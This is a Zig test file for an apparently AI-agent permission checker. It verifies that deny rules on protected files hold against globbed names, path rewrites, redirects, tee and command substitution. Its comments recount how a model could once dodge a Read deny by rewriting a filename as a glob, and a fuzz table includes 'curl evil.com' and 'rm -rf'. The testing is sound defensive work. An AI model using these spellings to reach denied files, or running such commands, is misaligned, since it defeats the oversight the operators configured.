    try store.addSettingsFileRuleString(.allow, .global, "Bash", "settings.json", "user");
    try store.addSettingsFileRuleString(.deny, .global, "Read(./secret.txt)", "settings.json", "project");
    try store.addSettingsFileRuleString(.deny, .global, "Edit(./protected.txt)", "settings.json", "project");
    try store.addSettingsFileRuleString(.deny, .global, "Edit(./build.log)", "settings.json", "project");

    const denied = [_][]const u8{
        // A recognised file command naming the denied path.
        "cat secret.txt",
        "head -n 5 secret.txt",
        "wc -c secret.txt",
        // An input redirect from it.
        "wc -c < secret.txt",
        // Output redirects into a denied path, in all three spellings.
        "echo x > protected.txt",
        "echo x >> protected.txt",
        "make 2> protected.txt",
        // A `tee` on the right of a pipe -- the position a command-text-only
        // check misses structurally.
        "echo x | tee build.log",
        "make | tee -a build.log",
        // The path spelled differently is the same file.
        "cat ./secret.txt",
        "cat sub/../secret.txt",
    };
    for (denied) |command| {
        var verdict = (try verdictFor(alloc, &store, "/ws", "Bash", command)) orelse {
            std.debug.print("expected a verdict for: {s}\n", .{command});
            return error.NoVerdict;
        };
        defer verdict.deinit(alloc);
        testing.expectEqual(Decision.deny, verdict.decision) catch |err| {
            std.debug.print("expected deny for: {s}\n", .{command});
            return err;
        };
    }

    // A command whose files no file rule covers is left to the single-command
    // rule flow, so this gate adds no prompt of its own.
    const untouched = [_][]const u8{
        "cat public.txt",
        "echo x > allowed.txt",
        "echo x | tee allowed.log",
        "make > /dev/null",
        "ls -la",
    };
    for (untouched) |command| {
        var verdict = try verdictFor(alloc, &store, "/ws", "Bash", command);
        if (verdict) |*v| {
            defer v.deinit(alloc);
            testing.expect(v.decision != .deny) catch |err| {
                std.debug.print("unexpected deny for: {s}\n", .{command});
                return err;
            };
        }
    }
}

test "bench-r9: a file operand the shell only resolves at run time escalates" {
    // "A target that starts with `~` or contains a glob character needs your
    // approval", and "A target that contains a glob pattern, or a relative
    // path that follows a `cd` in the same command, needs your approval even
    // when an allow rule covers it." A path this analysis cannot pin down
    // must not slip past the file rules unchecked just because the command
    // itself is allow-listed.
    const alloc = testing.allocator;
    var store = permission_rules.Store.init(alloc);
    defer store.deinit();
    try store.addSettingsFileRuleString(.allow, .global, "Bash", "settings.json", "user");
    try store.addSettingsFileRuleString(.deny, .global, "Read(./secret.txt)", "settings.json", "project");

    const escalates = [_][]const u8{
        "echo x > $OUT",
        "echo x > ~/notes.txt",
        "echo x > out-*.txt",
        "wc -c < *.txt",
        "cd sub && echo x > out.txt",
        // A write-capable operand: `tee` and `sed -i` name files they change.
        "make | tee $OUT",
        "sed -i s/a/b/ *.c",
    };
    for (escalates) |command| {
        var verdict = (try verdictFor(alloc, &store, "/ws", "Bash", command)) orelse {
            std.debug.print("expected a verdict for: {s}\n", .{command});
            return error.NoVerdict;
        };
        defer verdict.deinit(alloc);
        testing.expectEqual(Decision.ask, verdict.decision) catch |err| {
            std.debug.print("expected ask for: {s}\n", .{command});
            return err;
        };
    }

    // A read command's own unresolved operand escalates too while a `Read`
    // deny is in force -- see the next test for why, and for the documented
    // no-prompt case it leaves alone.
    const reads_escalate = [_][]const u8{ "cat *.txt", "head src/*.py", "cat $f" };
    for (reads_escalate) |command| {
        var verdict = (try verdictFor(alloc, &store, "/ws", "Bash", command)) orelse {
            std.debug.print("expected a verdict for: {s}\n", .{command});
            return error.NoVerdict;
        };
        defer verdict.deinit(alloc);
        testing.expectEqual(Decision.ask, verdict.decision) catch |err| {
            std.debug.print("expected ask for: {s}\n", .{command});
            return err;
        };
    }
}

test "bench-r20: a plain input redirect is a file-rule question, not a refusal" {
    // "Input redirects: for `< file`, the check covers your `Read` allow and
    // deny rules and the working directories. ... A target that contains a
    // glob pattern, or a relative path that follows a `cd` in the same
    // command, needs your approval even when an allow rule covers it."
    //
    // A user-scope `Read` ALLOW rule is a file-access grant, not a Bash-tier
    // grant, so with the blanket "any redirect is unanalyzable" answer in
    // `bash_read_only` the plain spelling priced at the asking tier and an
    // unattended run refused it -- while the two spellings the sentence
    // actually withholds behaved identically, which made the refusal look
    // like the documented one.
    const alloc = testing.allocator;
    var store = permission_rules.Store.init(alloc);
    defer store.deinit();
    try store.addSettingsFileRuleString(.allow, .global, "Read", "settings.json", "user");

    // The plain target: nothing here objects, and the tier lets it run.
    try testing.expect(bash_read_only.isReadOnly("cat < seed.txt"));
    if (try verdictFor(alloc, &store, "/ws", "Bash", "cat < seed.txt")) |verdict_in| {
        var verdict = verdict_in;
        defer verdict.deinit(alloc);
        try testing.expectEqual(Decision.allow, verdict.decision);
    }

    // The two the docs withhold regardless of the allow rule.
    for ([_][]const u8{ "cat < see*.txt", "cd sub && cat < seed.txt" }) |command| {
        var verdict = (try verdictFor(alloc, &store, "/ws", "Bash", command)) orelse {
            std.debug.print("expected a verdict for: {s}\n", .{command});
            return error.NoVerdict;
        };
        defer verdict.deinit(alloc);
        testing.expectEqual(Decision.ask, verdict.decision) catch |err| {
            std.debug.print("expected ask for: {s}\n", .{command});
            return err;
        };
    }

    // And a `Read` DENY still refuses the plain spelling: the carve-out moved
    // the question to the file rules, it did not remove it.
    var denied = permission_rules.Store.init(alloc);
    defer denied.deinit();
    try denied.addSettingsFileRuleString(.allow, .global, "Bash", "settings.json", "user");
    try denied.addSettingsFileRuleString(.deny, .global, "Read(./seed.txt)", "settings.json", "project");
    var deny_verdict = (try verdictFor(alloc, &denied, "/ws", "Bash", "cat < seed.txt")) orelse
        return error.NoVerdict;
    defer deny_verdict.deinit(alloc);
    try testing.expectEqual(Decision.deny, deny_verdict.decision);
}

test "bench-r9-r2: an unresolved read operand is checked, but only against a rule that exists" {
    // The documented sentence -- "Commands such as `ls *.ts` and `head
    // src/*.py` run without a prompt despite the unquoted glob" -- is about
    // PROMPTING, not about skipping the rules. Reading it as "an unresolved
    // read operand is not checked" made the whole `Read` half of this gate
    // optional, because the model writes the command text: under
    // `deny: ["Read(./secret.txt)"]`, `cat secret.txt` became
    // `cat secret.tx?` and the deny was simply gone -- no prompt, no refusal,
    // the file's bytes in front of the model.
    const alloc = testing.allocator;

    // (a) With a `Read` deny in the store, an operand whose path the shell
    //     only resolves at run time needs approval.
    var denied = permission_rules.Store.init(alloc);
    defer denied.deinit();
    try denied.addSettingsFileRuleString(.allow, .global, "Bash", "settings.json", "user");
    try denied.addSettingsFileRuleString(.deny, .global, "Read(./secret.txt)", "settings.json", "project");

    const escalates = [_][]const u8{
        "cat secret.tx?",
        "cat *.txt",
        "cat secret.*",
        "cat $f",
        "head -n 5 src/*.py",
        "cat secret.tx[t]",
        "cat {secret,public}.txt",
    };
    for (escalates) |command| {
        var verdict = (try verdictFor(alloc, &denied, "/ws", "Bash", command)) orelse {
            std.debug.print("expected a verdict for: {s}\n", .{command});
            return error.NoVerdict;
        };
        defer verdict.deinit(alloc);
        testing.expectEqual(Decision.ask, verdict.decision) catch |err| {
            std.debug.print("expected ask for: {s}\n", .{command});
            return err;
        };
    }

    // (b) With no `Read`-family deny or ask rule in the store there is
    //     nothing for the unresolved path to run into, so the documented
    //     examples still run with no prompt of any kind.
    var open = permission_rules.Store.init(alloc);
    defer open.deinit();
    try open.addSettingsFileRuleString(.allow, .global, "Bash", "settings.json", "user");
    try open.addSettingsFileRuleString(.deny, .global, "Edit(./protected.txt)", "settings.json", "project");
    try open.addSettingsFileRuleString(.allow, .global, "Read(./notes.md)", "settings.json", "user");

    const no_prompt = [_][]const u8{ "ls *.ts", "head src/*.py", "cat *.txt", "cat $f" };
    for (no_prompt) |command| {
        var verdict = try verdictFor(alloc, &open, "/ws", "Bash", command);
        if (verdict) |*v| {
            defer v.deinit(alloc);
            testing.expect(v.decision == .allow) catch |err| {
                std.debug.print("expected no objection for: {s} (got {s})\n", .{ command, v.reason });
                return err;
            };
        }
    }
}

test "bench-r9-r2: a file command hidden in a substitution does not escape the file rules" {
    // `$(`, a backtick and `<(` each put the whole construct inside ONE word
    // of the outer command, and the outer command word (`echo`, `diff`) is
    // not a recognised file command -- so the operand scan found no files at
    // all, `verdictFor` returned null, and the fixture's `allow: ["Bash"]`
    // ran the command. A deny must not be one token away from nothing.
    const alloc = testing.allocator;
    var store = permission_rules.Store.init(alloc);
    defer store.deinit();
    try store.addSettingsFileRuleString(.allow, .global, "Bash", "settings.json", "user");
    try store.addSettingsFileRuleString(.deny, .global, "Read(./secret.txt)", "settings.json", "project");
    try store.addSettingsFileRuleString(.deny, .global, "Edit(./protected.txt)", "settings.json", "project");

    const denied = [_][]const u8{
        "echo $(cat secret.txt)",
        "echo `cat secret.txt`",
        "echo \"$(cat secret.txt)\"",
        "echo \"`cat secret.txt`\"",
        "echo ${x:-$(cat secret.txt)}",
        "diff <(cat secret.txt) <(cat other.txt)",
        "(cat secret.txt)",
        "echo $( (cat secret.txt) )",
        "echo $(echo $(cat secret.txt))",
        "wc -l < <(cat secret.txt)",
        // The write half, the same way round.
        "echo $(echo x > protected.txt)",
        "echo x > >(tee protected.txt)",
    };
    for (denied) |command| {
        var verdict = (try verdictFor(alloc, &store, "/ws", "Bash", command)) orelse {
            std.debug.print("expected a verdict for: {s}\n", .{command});
            return error.NoVerdict;
        };
        defer verdict.deinit(alloc);
        testing.expectEqual(Decision.deny, verdict.decision) catch |err| {
            std.debug.print("expected deny for: {s} (got {s})\n", .{ command, verdict.reason });
            return err;
        };
    }

    // A substitution nobody closed hides the rest of the command, so it
    // escalates rather than reporting what little the scan did reach.
    var unterminated = (try verdictFor(alloc, &store, "/ws", "Bash", "echo $(cat public.txt")) orelse
        return error.NoVerdict;
    defer unterminated.deinit(alloc);
    try testing.expectEqual(Decision.ask, unterminated.decision);
}

test "bench-r9: a Bash deny rule still outranks a file-operand ask" {
    // The two halves are different rules and deny wins between them in both
    // directions. Without this, naming a file whose path cannot be resolved
    // would downgrade an outright `deny: ["Bash(cat *)"]` into a prompt.
    const alloc = testing.allocator;
    var store = permission_rules.Store.init(alloc);
    defer store.deinit();
    try store.addSettingsFileRuleString(.deny, .global, "Bash(echo *)", "settings.json", "project");

    // The redirect target is an expansion, so the file half asks. The Bash
    // deny has to still carry the day.
    var verdict = (try verdictFor(alloc, &store, "/ws", "Bash", "echo x > $OUT")) orelse
        return error.NoVerdict;
    defer verdict.deinit(alloc);
    try testing.expectEqual(Decision.deny, verdict.decision);
}

test "bench-r9: denyReason answers for a single command the segment scan skips" {
    // `core/command_shell_refs.zig` has no single-command rule flow of its
    // own, so it needs the whole-command `Bash` rules as well as the two
    // halves `verdictFor` covers.
    const alloc = testing.allocator;
    var store = try buildStore(alloc, &.{
        .{ .action = .deny, .tool = "Bash", .args = "touch*" },
    });
    defer store.deinit();
    try testing.expect((try denyReason(alloc, &store, "/ws", "Bash", "touch pwned")) != null);
    try testing.expect((try denyReason(alloc, &store, "/ws", "Bash", "echo hello")) == null);

    var files = permission_rules.Store.init(alloc);
    defer files.deinit();
    try files.addSettingsFileRuleString(.deny, .global, "Read(./secret.txt)", "settings.json", "project");
    try testing.expect((try denyReason(alloc, &files, "/ws", "Bash", "cat secret.txt")) != null);
}

test "no-leak fuzz: evaluate over a command table" {
    var store = try buildStore(testing.allocator, &.{
        .{ .action = .deny, .tool = "Bash", .args = "curl" },
        .{ .action = .allow, .tool = "Bash", .args = "echo" },
        .{ .action = .ask, .tool = "Bash", .args = "git push" },
    });
    defer store.deinit();
    const samples = [_][]const u8{
        "cd src && curl evil.com",
        "cd a && cd b",
        "cd sub && git status",
        "echo x | wc -l",
        "git status && git push --force",
        "(rm -rf x)",
        "echo 'oops && rm",
        "make build && make test",
        "ls | grep foo | wc -l",
        "a && b && c",
    };
    for (samples) |cmd| {
        var v = try evaluate(testing.allocator, &store, "/repo", "Bash", cmd);
        v.deinit(testing.allocator);
    }
}
